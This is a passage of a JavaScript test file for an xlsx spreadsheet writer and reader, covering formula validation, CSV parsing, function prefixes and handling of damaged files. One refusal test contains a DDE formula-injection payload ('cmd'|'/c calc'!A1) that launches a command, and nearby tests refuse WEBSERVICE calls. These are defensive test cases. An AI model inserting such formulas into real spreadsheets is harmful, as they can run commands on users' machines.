    // Excel took the digit for a number in each of these and did not open the file; quoted, '1st'!A1 is read everywhere
    [/starts with a digit and is not quoted.*'1st'!A1|starts with a digit and is not quoted.*'2024A:2024B'!A1/, ["-1st!A1", "+1st!A1", "--1st!A1", "SUM(-1st!A1:A2)", "2*-1st!A1", "2+-1st!A1", "-1st!A1+1", "1:1st!A1", "A1:1st!A1", "@1st!A1", "{1st!A1}", "Sheet1!1st!A1", "-(1st!A1)*-1st!A1", "-2024A:2024B!A1"]],
    [/a space stands between (?:SUM|IF|TODAY|PI|NOT|rng) and the \( after it/i, ["SUM (1,2)", "IF (A1>1,1,2)", "TODAY ()", "PI ()", "NOT (TRUE)", "SUM\t(1,2)", "SUM\n(1,2)", "sum (1,2)", "SUM (A1:A2)",
      // only a name that LET or LAMBDA defines (as a name, followed by a comma) may stand before a space and a (: see below
      "LET(a,1,SUM (A1))", "LET(x,rng,rng (B1))", "IF(rng,1,rng (A1))", "LAMBDA(x,SUM (1))(2)", "LET(x,SUM (A1:A2),1)", "LET(x,1,y,rng,rng (B1))", "LET(x,1,SUM(rng),2,rng (B1))", "rng (B1)"]],
    [/a space stands between two values/, ["FALSE ()", "1 2", "1 A1", "A1 1", "1 AND B1", "IF(A1>1 AND B1<2,1,0)", "TRUE FALSE", "TRUE 1", "A1 TRUE", "\"a\" \"b\"", "\"a\" A1", "A1 \"a\"",
      "1 (2)", "TRUE (A1)", "(A1:B2) \"a\"", "SUM(A1:A2) 5", "(A1) 1", "x 5", "LET(x,1,x 2)", "1 'Sheet1'!A1", "TRUE 'Sheet1'!A1", "\"a\" 'Sheet1'!A1", "1 2:3",
      "1 1/0", "1  1/2", "1 1 /2", "1 1/ 2", "1.5 1/2", "1 1.5/2", "1 1/2.5", "1 1/2 3", "TRUE 1/2", "A1 1/2", "1 1E2/3",
      "1 2024Data!A1", "\"a\" 2024Data!A1", "TRUE 2024Data!A1"]],
    [/a ! has no sheet name before it/, ["!A1", "SUM(!A1)", "A1+!B1"]],
    [/a \? is not an operator/, ["A1>1 ? \"x\" : \"y\""]],
    [/spill operator/, ["A1#", "SUM(A1#)"]],
  ];
  for (const [re, list] of refusals) for (const f of list) throwsX(() => oneSheet("Sheet1", f), re);
  const written = [
    "SUM(1,2)", "NOW()", "PI()", "TRUE()", "FALSE()", "LAMBDA(x,x+1)(5)", "IF(A1>1,\"big\",\"small\")", "IF(A1>1,\"a,b\",\"c\")",
    // 255 arguments is the most; commas in an array constant, in a text and in a sheet name are not arguments, and each call counts its own
    "SUM(" + many(255, () => "1") + ")", "SUM({" + many(400, (i) => String(i)) + "})", "SUM(" + many(200, () => "1") + ",SUM(" + many(200, () => "2") + "))",
    "SUM(\"" + many(300, () => "a") + "\")", "SUM('a,b,c,d'!A1,1)",
    // a space between cell ranges is their intersection; a name, a sheet and an error value
    "A1:B2 (B1:C2)", "A1 (B1)", "A:A (B1:B2)", "LET(x,A1:B2,x (B1))", "A1:A2 (B1)", "A1:A2 A2:A3", "Sheet1!A1:B2 B1:C2", "A1 AND B1", "x y", "SUM(1:3 A1:C1)",
    "Sheet1!A1=B1", "Sheet1!#REF!", "#REF!=1", "IF(#REF!=1,1,2)", "#N/A=1", "#REF!>1", "#NAME?=1", "IFERROR(1,#NAME?)", "IFERROR(A1/0,#N/A)", "#DIV/0!", "ISERROR(#VALUE!)", "A1?B1",
    "1E5", "1E+5", "1.5E-3", ".5", "5.", "5%", "5%+1", "5 %", "1 /2", "2^2^3", "-(1)", "1+(2)", "-A1", "+A1", "--A1", "A1^2",
    "{1,2;3,4}", "{\"a\",\"b\"}", "{1;2;3}", "SUM({1,2,3}*2)", "SUM({1,2}  )", "1:3", "SUM(Sheet1!1:1)", "Sheet1!$A$1", "Sheet1!A:A", "SUM(Sheet1!A1:A3)", "'Sheet1'!A1", "'Sheet1'!A1:B2", "Sheet1!A1+Sheet1!B1",
    "SUM( 1 , 2 )", "A1 :B2", "A1: B2", "A1 :B2 B1:C2", "SUM(A1,B1,)", "SUM(,A1)", "SUM(A1, B1)", "IF(A1 > 1, \"a\", \"b\")", "A1 & \" \" & B1", "IF(AND(A1>1, B1<2), 1, 0)",
    "VLOOKUP(A1, A1:B2, 2, FALSE)", "ROUND( A1 , 2 )", "1 + 2", "LET(x, 5, y, 6, x + y)", "IF(A1>1,\n1,\n2)", "INDEX(A1:C2,1,1):INDEX(A1:C2,2,2)", "SUMPRODUCT((A1:A2>1)*(B1:B2))",
    "IF(A1=\"\",\"\",A1)", "A1<>B1", "A1>=B1", "A1<=B1", "(A1+B1)/(C1-1)", "NOT(TRUE)", "A1&\"%\"", "TEXT(A1,\"0.0%\")", "A1*5%", "XLOOKUP(A1,B:B,C:C,\"n/a\")", "SUM(A1:INDEX(A:A,2))",
    "COUNTIF(A:A,\">\"&B1)", "'My Sheet'!A1+'it''s'!B2", "SUM(RTD:RTE)", "RTD:RTD", "A1 'Sheet1'!A1", "SUM(1:3 'Sheet1'!A1:C1)",
    // a whole number, one space and a fraction is a mixed fraction: Excel reads 1 1/2 as 1.5
    "1 1/2", "3 1/4+1", "SUM(1 1/2,2)", "1 1/2/2", "-1 1/2", "10 12/5", "1 0/2",
    // a sheet whose name starts with a digit needs no quotes (Excel calculated each of these; the 3-D ones too)
    "2024Data!A1", "SUM(2024_Data!A1:A2)", "1st!A1+1", "3D!A1:B2", "2024Q1!A1", "SUM(2024!A1:A2)", "1E5A!A1", "1e5!A1", "SUM(2024.5Data!A1:A2)", "SUM(2024.Data!A1:A2)",
    "IF(A1>0,2024Data!A2,0)", "SUM(2024Data!$A$1:$A$2)", "SUM(2024Data!A:A)", "A1:A2 2024Data!A2:A2", "SUM(2024A:2024B!A1)", "SUM(2024A:Sheet3!A1)", "SUM(2024Data!A1)*2",
    // where Excel read 1st as a sheet, as it reads a name that starts with a letter: after a ( , an operator with a value before it, or a space
    "SUM( 1st!A1)", "1 + 1st!A1", "1+\n1st!A1", "A1 -1st!A1", "-(1st!A1)+1", "1-1st!A1", "1*1st!A1", "1/1st!A1", "1^1st!A1", "1&1st!A1", "1=1st!A1", "1<1st!A1", "1>1st!A1", "1<>1st!A1",
    "1>=1st!A1", "IF(1,1st!A1)", "SUM(1,1st!A1)", "{1,2}+1st!A1", "1st!A1%", "A1 1st!A1", "NOT(1st!A1)", "SUM(A1:A2,1st!A1:A2)", "IF(1st!A1>1,1st!A2,1st!A1)", "(1st!A1)", "1st!A1+1st!A2",
    // a name that LET or LAMBDA defines, used as an intersection with a ( range (Excel gave 2 and 6 for the first two)
    "LET(rng,A1:B2,rng (B1))", "LET(rng,A1:B2,SUM(rng (B1:B2)))", "LET(Rng,A1:B2,rng (B1))", "LET(a,1,rng,A1:B2,rng (B1))", "LET(rng , A1:B2 , rng (B1))", "_xlfn.LET(rng,A1:B2,rng (B1))",
    "LAMBDA(rng,rng (B1))(A1:B2)", "LAMBDA(a,rng,rng (B1))(1,A1:B2)", "LET(f,LAMBDA(rng,rng (B1)),f(A1:B2))",
  ];
  for (const f of written) assert.doesNotThrow(() => oneSheet("Sheet1", f), f);
  // the same limit for any call, wherever the long one stands
  throwsX(() => oneSheet("F", "IF(A1," + many(300, () => "SUM(1)") + ")"), /more than 255 arguments/);
  throwsX(() => oneSheet("F", "SUM(1)+SUM(2,SUM(" + many(256, () => "2") + "))"), /more than 255 arguments/);
  throwsX(() => oneSheet("F", "SUM(" + many(256, () => "1") + ",\"a,b\")"), /more than 255 arguments/);
  // the text paths read the formula whole and say which cell it is in
  throwsX(() => buildXlsx("a,b\n1,=IF(A1>1,'big','small')"), /cell B2.*single quotes that is not followed by !/);
  throwsX(() => buildXlsx("a\tb\n1\t=IF(A1>1 AND B1<2,1,0)"), /cell B2.*a space stands between two values/);
  throwsX(() => buildXlsx("a\n=SUM(" + many(256, () => "1") + ")"), /cell A2.*more than 255 arguments/);
  assert.doesNotThrow(() => buildXlsx("a\n=SUM(" + many(255, () => "1") + ")"));
  // a call or a link in a formula that is also badly quoted is refused for what it is
  throwsX(() => oneSheet("F", "WEBSERVICE('x')"), /calls WEBSERVICE\(\)/);
  throwsX(() => oneSheet("F", "'cmd'|'/c calc'!A1"), /DDE link/);
  throwsX(() => oneSheet("F", "'[x.xlsx]S'!A1+'a'"), /another workbook/);
});

test("a formula with commas works in a CSV sheet, as it does in a tab sheet", T, () => {
  const rows = (t) => parseSheetsText(t).sheets[0].rows;
  assert.deepEqual(rows("a,b,total\n1,2,=SUM(A2,B2)"), [["a", "b", "total"], [1, 2, { formula: "SUM(A2,B2)" }]]);
  assert.deepEqual(rows("a,b\n1.234,=ROUND(A2,2),x"), [["a", "b"], [1.234, { formula: "ROUND(A2,2)" }, "x"]]);
  assert.deepEqual(rows("=IF(A2>1,\"big\",\"small\"),z"), [[{ formula: "IF(A2>1,\"big\",\"small\")" }, "z"]]);
  assert.deepEqual(rows("x, =SUM(A1,B1) ,y"), [["x", { formula: "SUM(A1,B1)" }, "y"]], "spaces around a formula cell");
  assert.deepEqual(rows("=A1&\", \"&B1,next"), [[{ formula: "A1&\", \"&B1" }, "next"]], "a comma in a text in the formula");
  assert.deepEqual(rows("=\"a,b\",c"), [[{ formula: "\"a,b\"" }, "c"]]);
  assert.deepEqual(rows("='a,b'!A1,c"), [[{ formula: "'a,b'!A1" }, "c"]], "a comma in a sheet name");
  assert.deepEqual(rows("={1,2;3,4},c"), [[{ formula: "{1,2;3,4}" }, "c"]], "an array constant");
  assert.deepEqual(rows("=SUM(A1,IF(B1,2,3)),=MAX(1,2)"), [[{ formula: "SUM(A1,IF(B1,2,3))" }, { formula: "MAX(1,2)" }]], "nested parentheses, two formulas in a row");
  assert.deepEqual(rows("=1+1,=2+2\n=3,4"), [[{ formula: "1+1" }, { formula: "2+2" }], [{ formula: "3" }, 4]]);
  // a formula that is only the text of a cell in quotes, or starts after an apostrophe, is still text
  assert.deepEqual(rows("\"=SUM(A1,B1)\",'=SUM(A1,B1),x"), [["=SUM(A1,B1)", "=SUM(A1", "B1)", "x"]], "quote the cell to keep commas in a text that starts with =");
  // a tab sheet is as before
  assert.deepEqual(rows("a\tb\n=SUM(A1,B1)\t=IF(A1,\"x\",\"y\")"), [["a", "b"], [{ formula: "SUM(A1,B1)" }, { formula: "IF(A1,\"x\",\"y\")" }]]);
  // a heading after a formula with ", " in its text is still a heading
  const two = parseSheetsText("a\n=A1&\", \"&B1\n## S2\nx").sheets;
  assert.deepEqual(two.map((s) => s.name), ["Sheet1", "S2"]);
  assert.deepEqual(two[1].rows, [["x"]]);
  // an unbalanced formula is not silently split: the message names the cell
  throwsX(() => buildXlsx("a,b\n1,=SUM(A1,B1"), /cell B2.*a \( is never closed/);
  throwsX(() => buildXlsx("a,b\n=SUM(A1,B1),3,\"x"), /never closed/);
  // written, it is one formula in one cell, and no stray text beside it
  const buf = buildXlsx("a,b,total\n1,2,=SUM(A2,B2)\n3,4,=IF(A3>1,\"big\",\"small\")");
  const res = readXlsx(buf, { formulas: true });
  assert.equal(res.sheets[0].used, "A1:C3");
  assert.deepEqual(res.selected[0].formulas.map((f) => f.cell + " " + f.formula), ["C2 SUM(A2,B2)", "C3 IF(A3>1,\"big\",\"small\")"]);
  assert.match(readZip(buf).text("xl/worksheets/sheet1.xml"), /<c r="C2"><f>SUM\(A2,B2\)<\/f><\/c>/);
});

// (A test can only look at the package. A workbook like this one was also opened in the real
// Excel and spilled as it should, see the note above SPILLS in xlsx.js.)
test("formulas that can spill are written as dynamic array formulas, with the metadata Excel needs", T, () => {
  const buf = buildXlsx({ sheets: [{ name: "D", header: false, rows: [[1], [2], [2], [{ formula: "UNIQUE(A1:A3)" }, { formula: "SORT(A1:A3)" }, { formula: "SEQUENCE(10)" }, { formula: "SUM(UNIQUE(A1:A3))" }, { formula: "SUM(A1:A3)" }]] }] });
  const z = readZip(buf);
  const sheet = z.text("xl/worksheets/sheet1.xml");
  assert.match(sheet, /<c r="A4" cm="1"><f t="array" ref="A4">_xlfn\.UNIQUE\(A1:A3\)<\/f><\/c>/);
  assert.match(sheet, /<c r="B4" cm="1"><f t="array" ref="B4">_xlfn\._xlws\.SORT\(A1:A3\)<\/f><\/c>/);
  assert.match(sheet, /<c r="C4" cm="1"><f t="array" ref="C4">_xlfn\.SEQUENCE\(10\)<\/f><\/c>/);
  assert.match(sheet, /<c r="D4" cm="1"><f t="array" ref="D4">SUM\(_xlfn\.UNIQUE\(A1:A3\)\)<\/f><\/c>/);
  assert.match(sheet, /<c r="E4"><f>SUM\(A1:A3\)<\/f><\/c>/, "a formula that gives one value stays an ordinary formula");
  // the metadata part, its relationship and its content type
  for (const n of z.names) X.parse(z.text(n)); // every part is well-formed
  assert.ok(z.has("xl/metadata.xml"));
  const meta = X.parse(z.text("xl/metadata.xml"));
  assert.equal(meta.local, "metadata");
  assert.equal(X.find(meta, "metadataType").attrs.name, "XLDAPR");
  assert.equal(X.find(X.find(meta, "futureMetadata"), "dynamicArrayProperties").attrs.fDynamic, "1");
  assert.match(z.text("xl/metadata.xml"), /<rc t="1" v="0"\/>/);
  assert.match(z.text("xl/_rels/workbook.xml.rels"), /Type="http:\/\/schemas\.openxmlformats\.org\/officeDocument\/2006\/relationships\/sheetMetadata" Target="metadata\.xml"/);
  assert.match(z.text("[Content_Types].xml"), /PartName="\/xl\/metadata\.xml" ContentType="application\/vnd\.openxmlformats-officedocument\.spreadsheetml\.sheetMetadata\+xml"/);
  // every relationship id is still its own
  const ids = [...z.text("xl/_rels/workbook.xml.rels").matchAll(/Id="(rId\d+)"/g)].map((m) => m[1]);
  assert.equal(new Set(ids).size, ids.length);
  // it reads back as it was typed
  assert.deepEqual(readXlsx(buf, { formulas: true }).selected[0].formulas.map((f) => f.cell + " " + f.formula), ["A4 UNIQUE(A1:A3)", "B4 SORT(A1:A3)", "C4 SEQUENCE(10)", "D4 SUM(UNIQUE(A1:A3))", "E4 SUM(A1:A3)"]);
  // a workbook without such a formula has no metadata at all
  const plain = readZip(buildXlsx({ sheets: [{ name: "P", rows: [[{ formula: "SUM(A1:A3)" }, { formula: "XOR(A1,B1)" }]] }] }));
  assert.ok(!plain.has("xl/metadata.xml"));
  assert.ok(!/metadata|cm=/.test(plain.text("xl/worksheets/sheet1.xml") + plain.text("[Content_Types].xml") + plain.text("xl/_rels/workbook.xml.rels")));
  // the same input gives the same bytes
  assert.ok(buf.equals(buildXlsx({ sheets: [{ name: "D", header: false, rows: [[1], [2], [2], [{ formula: "UNIQUE(A1:A3)" }, { formula: "SORT(A1:A3)" }, { formula: "SEQUENCE(10)" }, { formula: "SUM(UNIQUE(A1:A3))" }, { formula: "SUM(A1:A3)" }]] }] })));
});

test("functions added after Excel 2007 are written with their prefix, FORECAST.ETS and FILTERXML among them", T, () => {
  const sheet = (f) => readZip(oneSheet("F", f)).text("xl/worksheets/sheet1.xml").match(/<f[^>]*>(.*?)<\/f>/)[1];
  assert.equal(sheet("FORECAST.ETS(5,A1:A10,B1:B10)"), "_xlfn.FORECAST.ETS(5,A1:A10,B1:B10)");
  assert.equal(sheet("FORECAST.ETS.CONFINT(5,A1:A10,B1:B10)"), "_xlfn.FORECAST.ETS.CONFINT(5,A1:A10,B1:B10)");
  assert.equal(sheet("FORECAST.ETS.SEASONALITY(A1:A10,B1:B10)"), "_xlfn.FORECAST.ETS.SEASONALITY(A1:A10,B1:B10)");
  assert.equal(sheet("FORECAST.ETS.STAT(A1:A10,B1:B10,1)"), "_xlfn.FORECAST.ETS.STAT(A1:A10,B1:B10,1)");
  assert.equal(sheet("FILTERXML(\"<a>1</a>\",\"//a\")"), "_xlfn.FILTERXML(&quot;&lt;a&gt;1&lt;/a&gt;&quot;,&quot;//a&quot;)");
  assert.equal(sheet("FORECAST(5,A1:A10,B1:B10)"), "FORECAST(5,A1:A10,B1:B10)", "the old FORECAST has no prefix");
});

test("formulas that give no value are still listed when formulas are asked for", T, () => {
  const xml = "<row r=\"1\"><c r=\"A1\" t=\"str\"><f>IF(B1=1,\"\",C1)</f><v></v></c><c r=\"B1\"><v>1</v></c></row>" +
    "<row r=\"2\"><c r=\"A2\" t=\"str\"><f>IF(B2=1,\"\",C2)</f><v></v></c></row>" +
    "<row r=\"3\"><c r=\"A3\"><v>7</v></c><c r=\"B3\" t=\"str\"><f>IF(A3=1,\"\",C3)</f><v></v></c></row>";
  const res = readXlsx(mini([{ name: "S", xml }]), { formulas: true });
  assert.equal(res.sheets[0].used, "A1:B3");
  assert.deepEqual(lines(res), ["1: \t1", "2: ", "3: 7"]);
  assert.deepEqual(res.selected[0].formulas.map((f) => [f.cell, f.formula, f.value]), [["A1", "IF(B1=1,\"\",C1)", ""], ["A2", "IF(B2=1,\"\",C2)", ""], ["B3", "IF(A3=1,\"\",C3)", ""]]);
  // without formulas asked for, nothing about them is shown, as before
  const plain = readXlsx(mini([{ name: "S", xml }]));
  assert.deepEqual(lines(plain), ["1: \t1", "3: 7"]);
  assert.equal(plain.selected[0].formulas, undefined);
});

test("a row number past the last row of a sheet is not taken for a row", T, () => {
  for (const r of ["2000000000", "1e300", "1048577"]) {
    const buf = mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>7</v></c></row><row r=\"" + r + "\"><c><v>1</v></c></row>" }]);
    const res = readXlsx(buf);
    assert.equal(res.sheets[0].used, "A1:A2", "row r=" + r + " follows row 1");
    assert.equal(res.sheets[0].rows, 2);
    assert.deepEqual(lines(res), ["1: 7", "2: 1"]);
  }
  // the last row that exists is still read, and rows after it have no place
  const last = mini([{ name: "S", xml: "<row r=\"1048576\"><c><v>5</v></c></row><row><c><v>6</v></c></row><row r=\"3000000\"><c><v>8</v></c></row>" }]);
  const res = readXlsx(last);
  assert.equal(res.sheets[0].used, "A1048576");
  assert.deepEqual(lines(res), ["1048576: 5"]);
});

test("a damaged sheet that was not asked for does not stop the one that was", T, () => {
  const good = "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>";
  const buf = mini([{ name: "Alpha", xml: good }, { name: "Beta", xml: "<row r=\"1\"><c r=\"A1\"><v>2</v></c></row>" }]);
  // damage the second sheet: its CRC no longer matches, in the local header and in the directory
  const bad = Buffer.from(buf);
  const name = Buffer.from("xl/worksheets/sheet2.xml");
  let patched = 0;
  for (let i = 0; i + 46 + name.length <= bad.length; i++) {
    if (bad.readUInt32LE(i) === 0x04034b50 && bad.subarray(i + 30, i + 30 + name.length).equals(name)) { bad.writeUInt32LE((bad.readUInt32LE(i + 14) ^ 0xdeadbeef) >>> 0, i + 14); patched++; }
    if (bad.readUInt32LE(i) === 0x02014b50 && bad.subarray(i + 46, i + 46 + name.length).equals(name)) { bad.writeUInt32LE((bad.readUInt32LE(i + 16) ^ 0xdeadbeef) >>> 0, i + 16); patched++; }
  }
  assert.equal(patched, 2);
  throwsX(() => readXlsx(bad, { sheet: "Beta" }), /damaged/);
  const res = readXlsx(bad, { sheet: "Alpha" });
  assert.deepEqual(lines(res), ["1: 1"]);
  assert.deepEqual(res.sheets.map((s) => [s.name, s.used]), [["Alpha", "A1"], ["Beta", null]]);
  assert.match(res.notes.join(" | "), /Sheet "Beta" could not be read \(its part is damaged or too large\)/);
  // with nothing asked for both are read, and the damaged one is reported, not fatal when it is not chosen
  const all = readXlsx(bad, { sheet: 1 });
  assert.deepEqual(lines(all), ["1: 1"]);
});

test("formulas with commas survive the whole write tool path: text in, workbook out, text read back", T, () => {
  const buf = buildXlsx("## Calc\nx,y,sum,label\n1,2,=SUM(A2,B2),=IF(C2>2,\"big\",\"small\")");
  const back = readXlsx(buf);
  assert.deepEqual(lines(back), ["1: x\ty\tsum\tlabel", "2: 1\t2\t=SUM(A2,B2)\t=IF(C2>2,\"big\",\"small\")"]);
  assert.match(back.notes.join(" "), /2 formula cells have no saved result/);
});

test("parseSheetsText: a row that starts with '# ' is a row, a heading that holds no cell separator is a sheet", T, () => {
  assert.deepEqual(parseSheetsText("Name,Score\n# of attempts,3\nBob,4"), { sheets: [{ name: "Sheet1", rows: [["Name", "Score"], ["# of attempts", 3], ["Bob", 4]] }] });
  assert.deepEqual(parseSheetsText("# Samples,Count\nA,1").sheets[0].rows, [["# Samples", "Count"], ["A", 1]]);
  assert.deepEqual(parseSheetsText("a\n# x\ty\nb").sheets[0].rows, [["a"], ["# x", "y"], ["b"]]);
  assert.deepEqual(parseSheetsText("# One\na\n# Two\nb").sheets.map((s) => s.name), ["One", "Two"], "a single # with just a name is a heading");
  assert.deepEqual(parseSheetsText("## Q1, 2026\na").sheets.map((s) => s.name), ["Q1, 2026"], "## is a heading whatever the name holds");
  assert.deepEqual(parseSheetsText("## a,b\tc\nx").sheets.map((s) => s.name), ["a,b\tc"]);
  assert.deepEqual(parseSheetsText("#1 item,3\nx").sheets[0].rows, [["#1 item", 3], ["x"]]);
});

test("parseSheetsText: a heading is found with the quote rules of the delimiter the sheet is read with", T, () => {
  // a tab sheet: a comma and a quote in a cell do not open a quoted cell
  const tab = parseSheetsText("a\tb, \"c\n## S2\nx\ty").sheets;
  assert.deepEqual(tab.map((s) => s.name), ["Sheet1", "S2"]);
  assert.deepEqual(tab[0].rows, [["a", "b, \"c"]]);
  assert.deepEqual(tab[1].rows, [["x", "y"]]);
  // the quote of a cell that really opens one still hides a heading, in either kind of sheet
  assert.deepEqual(parseSheetsText("a\t\"b\n## not a sheet\nc\"\n## S2\nx").sheets.map((s) => s.name), ["Sheet1", "S2"]);
  assert.deepEqual(parseSheetsText("a,\"b\n## not a sheet\nc\"\n## S2\nx").sheets.map((s) => s.name), ["Sheet1", "S2"]);
  // a tab on a later line makes the whole sheet a tab sheet, as before
  assert.deepEqual(parseSheetsText("a,b\nx\ty,z").sheets[0].rows, [["a,b"], ["x", "y,z"]]);
  // each sheet has its own delimiter
  const mixed = parseSheetsText("a,\"b, c\"\n## T\nx\ty, \"z\n## U\n1,2").sheets;
  assert.deepEqual(mixed.map((s) => s.name), ["Sheet1", "T", "U"]);
  assert.deepEqual(mixed.map((s) => s.rows), [[["a", "b, c"]], [["x", "y, \"z"]], [[1, 2]]]);
});

test("formulas are written as the file must spell them (checked in Excel)", T, () => {
  const sheet = (f) => readZip(buildXlsx({ sheets: [{ name: "F", header: false, rows: [[{ formula: f }]] }] })).text("xl/worksheets/sheet1.xml").match(/<f[^>]*>(.*?)<\/f>/)[1];
  assert.equal(sheet("XLOOKUP(2,A1:C1,A1:C1)"), "_xlfn.XLOOKUP(2,A1:C1,A1:C1)");
  assert.equal(sheet("xlookup(2,A1:C1,A1:C1)"), "_xlfn.xlookup(2,A1:C1,A1:C1)");
  assert.equal(sheet("_xlfn.IFS(A1,1)"), "_xlfn.IFS(A1,1)", "an existing prefix is kept");
  assert.equal(sheet("IFS(A1,1)+TEXTJOIN(\",\",TRUE,A1:A2)"), "_xlfn.IFS(A1,1)+_xlfn.TEXTJOIN(&quot;,&quot;,TRUE,A1:A2)");
  assert.equal(sheet("FILTER(A1:A3,A1:A3>1)"), "_xlfn._xlws.FILTER(A1:A3,A1:A3&gt;1)");
  assert.equal(sheet("SORT(A1:A3)"), "_xlfn._xlws.SORT(A1:A3)");
  assert.equal(sheet("SUM(A1:A3)+VLOOKUP(1,A1:B2,2,0)+IFERROR(1,2)+NETWORKDAYS.INTL(1,2)"), "SUM(A1:A3)+VLOOKUP(1,A1:B2,2,0)+IFERROR(1,2)+NETWORKDAYS.INTL(1,2)", "older functions stay as they are");
  assert.equal(sheet("\"IFS(\"&IFS(1,2)"), "&quot;IFS(&quot;&amp;_xlfn.IFS(1,2)", "text in quotes is not touched");
  assert.equal(sheet("'IFS(1)'!A1+IFS(1,2)"), "'IFS(1)'!A1+_xlfn.IFS(1,2)", "nor is a sheet name");
  assert.equal(sheet("MyIFS(1)+Foo.IFS(1)+a2IFS(1)"), "MyIFS(1)+Foo.IFS(1)+a2IFS(1)", "a longer name is another name");
  // (2IFS(1) and IFS (1,2) are refused: Excel cannot open a file that holds either)
  // LET and LAMBDA name things, and Excel refuses a file where those names lack _xlpm.
  assert.equal(sheet("LET(x,2,x*A1)"), "_xlfn.LET(_xlpm.x,2,_xlpm.x*A1)");
  assert.equal(sheet("LET(a,1,b,a+1,a+b)"), "_xlfn.LET(_xlpm.a,1,_xlpm.b,_xlpm.a+1,_xlpm.a+_xlpm.b)");
  assert.equal(sheet("LET(f,LAMBDA(x,x*10),f(3))"), "_xlfn.LET(_xlpm.f,_xlfn.LAMBDA(_xlpm.x,_xlpm.x*10),_xlpm.f(3))");
  assert.equal(sheet("MAP(A1:C1,LAMBDA(v,v*2))"), "_xlfn.MAP(A1:C1,_xlfn.LAMBDA(_xlpm.v,_xlpm.v*2))");
  assert.equal(sheet("REDUCE(0,A1:C1,LAMBDA(acc,v,acc+v))"), "_xlfn.REDUCE(0,A1:C1,_xlfn.LAMBDA(_xlpm.acc,_xlpm.v,_xlpm.acc+_xlpm.v))");
  assert.equal(sheet("LET(x,\"x\",x&\"x\"&Sheet1!x1)"), "_xlfn.LET(_xlpm.x,&quot;x&quot;,_xlpm.x&amp;&quot;x&quot;&amp;Sheet1!x1)", "only the whole name, never inside text or a longer name");
  assert.equal(sheet("_xlfn.LET(_xlpm.x,2,_xlpm.x*A1)"), "_xlfn.LET(_xlpm.x,2,_xlpm.x*A1)", "idempotent");
  // the result of a date function is shown as a date
  const style = (f) => readZip(buildXlsx({ sheets: [{ name: "F", header: false, rows: [[{ formula: f }]] }] })).text("xl/worksheets/sheet1.xml").match(/<c r="A1"( s="(\d)")?>/)[2];
  assert.equal(style("TODAY()"), "2");
  assert.equal(style("DATE(2026,1,1)"), "2");
  assert.equal(style("EDATE(DATE(2026,1,1),1)"), "2");
  assert.equal(style("NOW()"), "3");
  assert.equal(style("DATE(2026,1,1)+7"), undefined, "arithmetic on a date is not told apart from a number");
  assert.equal(style("SUM(A1:A3)"), undefined);
  assert.equal(style("DATE(2026,1,1)+DATE(2026,1,2)"), undefined);
  assert.equal(style("DATE(2026,1,1)&\"\""), undefined);
});

test("a formula written is read back as it was typed", T, () => {
  const fs2 = ["XLOOKUP(2,A1:C1,A1:C1)", "LET(x,2,x*A1)", "SORT(A1:A3)", "IFS(A1>0,\"a\",TRUE,\"b\")", "SUM(A1:A3)", "'Résumé & Co'!B3*2", "\"quoted _x0041_ & <text>\"&A1"];
  const buf = buildXlsx({ sheets: [{ name: "F", header: false, rows: [fs2.map((formula) => ({ formula }))] }] });
  assert.deepEqual(readXlsx(buf, { formulas: true }).selected[0].formulas.map((f) => f.formula), fs2);
});

// ---------- the module as a whole ----------

test("text that reads back: write, read, write again, the same layout", T, () => {
  const rows = ["Name,Qty,Note", "Apple,3,\"a, b\"", "", "Pear,4,x", ",,end"];
  const res = readXlsx(buildXlsx(rows.join("\n")));
  assert.deepEqual(lines(res), ["1: Name\tQty\tNote", "2: Apple\t3\ta, b", "4: Pear\t4\tx", "5: \t\tend"]);
  // the lines the model sees are a tab-separated sheet again
  const tsv = res.selected[0].lines.map((l) => "\n".repeat(0) + l.text).join("\n");
  assert.equal(parseSheetsText(tsv).sheets[0].rows[1][2], "a, b");
});

test("100,000 rows are written and read in bounded time", { timeout: 60000 }, () => {
  const rows = [["id", "name", "value", "flag", "date"]];
  for (let i = 1; i <= 99999; i++) rows.push([i, "item " + (i % 977), i / 8, i % 2 === 0, { date: "2026-01-15" }]);
  const t0 = Date.now();
  const buf = buildXlsx({ sheets: [{ name: "Big", rows }] });
  const t1 = Date.now();
  const res = readXlsx(buf, { maxRows: 100000 });
  const t2 = Date.now();
  assert.equal(res.sheets[0].used, "A1:E100000");
  assert.equal(res.selected[0].lines.length, 100000);
  assert.equal(res.selected[0].lines[99999].text, "99999\titem 345\t12499.875\tFALSE\t2026-01-15");
  assert.equal(res.selected[0].truncated, null);
  const small = readXlsx(buf, { range: "A99998:E100000" });
  assert.deepEqual(small.selected[0].lines.map((l) => l.row), [99998, 99999, 100000]);
  assert.ok(t1 - t0 < 15000, "written in " + (t1 - t0) + " ms");
  assert.ok(t2 - t1 < 15000, "read in " + (t2 - t1) + " ms");
});

test("256 columns and 100 sheets", T, () => {
  const wide = [Array.from({ length: 256 }, (x, i) => "c" + i), Array.from({ length: 256 }, (x, i) => i)];
  const res = readXlsx(buildXlsx({ sheets: [{ name: "W", rows: wide }] }));
  assert.equal(res.sheets[0].used, "A1:IV2");
  assert.equal(res.selected[0].lastCol, "IV");
  assert.equal(res.selected[0].lines[1].text.split("\t")[255], "255");
  assert.equal(res.selected[0].truncated, null, "256 columns is the default cap and is not over it");
  const many = Array.from({ length: 100 }, (x, i) => ({ name: "S" + (i + 1), rows: [["sheet", i + 1]] }));
  const r100 = readXlsx(buildXlsx({ sheets: many }));
  assert.equal(r100.selected.length, 100);
  assert.equal(r100.selected[99].lines[0].text, "sheet\t100");
});

test("damaged packages end in a result or an XlsxError, never anything else", T, () => {
  // the fixture with a few characters of its XML cut, doubled, replaced or broken, and with raw bytes flipped
  const z = readZip(fs.readFileSync(FIXTURE));
  let seed = 12345;
  const rnd = (n) => {
    seed = (seed * 1103515245 + 12345) & 0x7fffffff;
    return seed % n;
  };
  let results = 0;
  let errors = 0;
  const run = (buf) => {
    try {
      readXlsx(buf, { formulas: true });
      results++;
    } catch (e) {
      assert.ok(e instanceof XlsxError, "only XlsxError, got " + (e && e.stack));
      errors++;
    }
  };
  for (let i = 0; i < 600; i++) {
    const parts = z.names.map((n) => ({ name: n, data: z.get(n) }));
    for (let j = 1 + rnd(3); j > 0; j--) {
      const p = parts[rnd(parts.length)];
      let s = Buffer.from(p.data).toString("utf8");
      const at = rnd(s.length || 1);
      const mode = rnd(5);
      if (mode === 0) s = s.slice(0, at);
      else if (mode === 1) s = s.slice(0, at) + s.slice(at + 1 + rnd(20));
